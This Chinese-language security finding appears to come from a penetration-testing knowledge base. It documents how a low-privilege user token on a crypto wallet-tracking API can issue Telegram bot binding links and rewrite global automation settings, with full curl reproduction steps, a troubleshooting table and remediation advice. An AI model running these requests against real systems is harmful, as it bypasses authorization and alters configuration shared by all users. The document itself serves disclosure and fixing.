# smart-money-api 低权 JWT 漏挂管理员守卫：Telegram 绑定深链签发 + 钱包发现自动化全局配置改写

## 0. 一句话结论
一个自助注册的 **role=user、permissions=[]** 账号（JWT payload 无 role/permissions）可以：
1. `POST /api/v1/settings/telegram/binding`（空 JSON `{}`）→ **201**，签发真实 Telegram 机器人 `SmartMoneyEyeBot` 的 `https://t.me/SmartMoneyEyeBot?start=<token>` 绑定深链（有效期约 300s），**无频控、无次数限制，每次 start 参数不同**。
2. `PATCH /api/v1/wallet-discovery/automation` → **200**，改写全实例共用的钱包发现自动化配置（`isEnabled` / `maxMintsPerRun` / `minHolders` / `minLiquidityUsd` / `minSmartScore` / `minTrades` 等），GET 回读确认落库。

同控制器的 `GET /api/v1/settings/collector` 对同一 token 返回 **403「Admin permission is required」**，`GET /api/v1/admin/feedback` 返回 **403「Operations management permission is required」** —— 说明不是「所有 Settings 路由都放行」，而是这两条路由被**漏挂 AdminGuard**。

## 1. 前置条件
- 目标 443 可达；`curl -k --noproxy '*'` 直连（证书 CN 与 IP 不一致，必须 `-k`；走平台/企业代理会被改写，是本类目标最常见假阴性）。
- 一个可收信邮箱；按当前实例注册链取 JWT：
  - 若有邮箱验证码：`POST /api/v1/auth/email-verification-code {"email":"..."}` → 201 `{"expiresIn":600}`，再 `POST /api/v1/auth/register {email,password,verificationCode}` → 201。
  - 若实例未强制验证码，可直接 `POST /api/v1/auth/register {email,password}` → 201。
- 关键判据：返回 `user.role="user"`、`permissions:[]`；JWT payload 内无 role/permissions 字段（排除管理员误测）。
- 串行 ≥1.5s；写面验证后**恢复原值**，不改生产关键阈值。

## 2. 复现步骤

```bash
H='https://<API_HOST>'
C=(--noproxy '*' -k -sS -A "$UA" -H 'Content-Type: application/json')
```

### Step 0 取低权 JWT
```bash
curl "${C[@]}" -X POST "$H/api/v1/auth/register" \
  -d '{"email":"<MAILBOX>","password":"<PASS>"}'
# 201 → {"accessToken":"...","user":{"role":"user","isAdmin":false,"permissions":[]}}
export TOK='<accessToken>'
```

### Step 1 阴性对照（证明守卫体系存在、token 确为低权）
```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/settings/collector"
# 403 / 79B  {"message":"Admin permission is required","error":"Forbidden","statusCode":403}
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/admin/feedback"
# 403  {"message":"Operations management permission is required"}
```

### Step 2 核心证据 A：无限签发真实机器人绑定深链
```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" \
  -X POST --data-binary '{}' "$H/api/v1/settings/telegram/binding"
# 201 / 219B
# {"success":true,"message":"Telegram binding link created",
#  "data":{"botUrl":"https://t.me/SmartMoneyEyeBot?start=q0Vk-9o2yL6B_ZTqDlnHMpMjuNjjoeox",
#          "botUsername":"SmartMoneyEyeBot","expiresAt":"2026-11-12T11:34:15.402Z"}}
# 重复调用（≥3s 间隔）：每次均 201，start 参数每次不同
```

### Step 3 核心证据 B：改写全局钱包发现自动化配置
```bash
# 3.1 先读基线，保存完整 JSON（后续原样回填，避免字段名猜错）
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/wallet-discovery/automation"
# 记录 baseline：maxMintsPerRun=20 等

# 3.2 只改一个字段（其余按 GET 返回原样回填；未知字段会被忽略）
curl "${C[@]}" -H "Authorization: Bearer $TOK" -X PATCH \
  --data '{"isEnabled":false,"maxMintsPerRun":21,"minHolders":30,"minLiquidityUsd":5000,"minSmartScore":80,"minTrades":5}' \
  "$H/api/v1/wallet-discovery/automation"
# 200 {"success":true,"message":"Wallet discovery automation updated","data":{"settings":{...}}}

# 3.3 回读确认落库
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/wallet-discovery/automation"
# 200 maxMintsPerRun=21（baseline 前为 20）

# 3.4 还原
curl "${C[@]}" -H "Authorization: Bearer $TOK" -X PATCH --data '{"maxMintsPerRun":20,...}' \
  "$H/api/v1/wallet-discovery/automation"
# 200；再 GET 回读 20
```

### Step 4 登录门对照
```bash
curl "${C[@]}" -X PATCH "$H/api/v1/wallet-discovery/automation" --data '{"maxMintsPerRun":20}'
curl "${C[@]}" "$H/api/v1/wallet-discovery/automation"
# 均 401 {"message":"Bearer token is required"}
```
→ 存在登录门，但没有管理员授权判定。

## 3. 判据（缺一不可）
1. 同一低权 JWT：`/settings/collector` 403，但 `/settings/telegram/binding` 201 且返回**真实 botUrl + start 令牌**。
2. 重复调用 binding 均 201、start 每次不同 → 服务端每次新签发令牌，且无频控。
3. `PATCH /wallet-discovery/automation` 200 **且 GET 回读值改变**（本例 maxMintsPerRun 20→21→20）→ 真落库非回显。
4. 同一 token 在 `/admin/feedback` 403 → 确认 token 是低权，不是管理员。
5. 无 token 时同路径 401（不是 403）→ 该路由只有登录门，没有管理员门。

## 4. 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| 401 `Bearer token is required` | 没带 Authorization；补 `Authorization: Bearer <JWT>`。 |
| 403 `Admin permission is required` | 该实例已修复/该路由守卫生效，本条不成立，收口。 |
| binding 201 但 botUrl 为空或直接 400 | 检查 `Content-Type: application/json` 且 body 至少 `{}`；部分实例要求 body 存在。 |
| PATCH 200 但 GET 未变 | 空实现（no-op）；判定一律以回读为准，不看响应文案。 |
| 注册 400/验证码过期 | 先走 `email-verification-code`，码 600s 过期；或换实例注册链。 |
| 走代理后 TLS 断/响应改写 | 一律 `--noproxy '*'` 直连，证书不匹配用 `-k`。 |
| 以为 PATCH `/settings/telegram` 能改收/发件人 | 该接口对 `botToken`/`chatId`/`apiBaseUrl` 静默剥离：写后 GET 与备份 diff=IDENTICAL、health telegram 恒 healthy「Bot token is valid.」、自建监听 0 回连。收/发件人改不了；**binding 深链是该系统暴露给低权账号的唯一 Telegram 通道写面**。 |

## 5. 影响边界（据实）
- **已确认**：任意自助注册低权账号可无限次签发真实机器人绑定令牌；可改写全实例共用的钱包发现自动化配置（影响所有用户的任务采集行为）。
- **本轮未验证**：绑定后把告警改投他处。绑定令牌约 300s 过期，需同轮完成「签发→打开深链→触发一条 medium 告警」，属下一步验证项。因此按**访问控制边界**而非告警劫持定级。
- 未实际打开深链完成绑定（除非授权）；写面验证完即恢复 `maxMintsPerRun=20`。

## 6. 修复建议
- 给 `/api/v1/settings/telegram/binding` 与 `/api/v1/wallet-discovery/automation` 补齐与 `/settings/collector` 相同的 AdminGuard；更稳妥的做法是把整个 `/settings/*` 与 `/wallet-discovery/*` 纳入控制器级 admin 中间件，避免逐路由漏挂。
- 绑定令牌签发增加频控与用途绑定（一次性、与用户 ID 强绑定、使用即失效）。
- 全局配置写接口增加审计日志与二次确认（变更前后值）。

## 7. 关联
- kb#28259：同主机 `/settings/{rules,telegram,rpc}` 漏挂管理员守卫（同为 AdminGuard 覆盖不全）。
- kb#28208：同主机 `/api/v1/health` + `/api/docs-json` 零鉴权泄露组件拓扑与 73 条接口清单（先读文档拿全路径再验证写面）。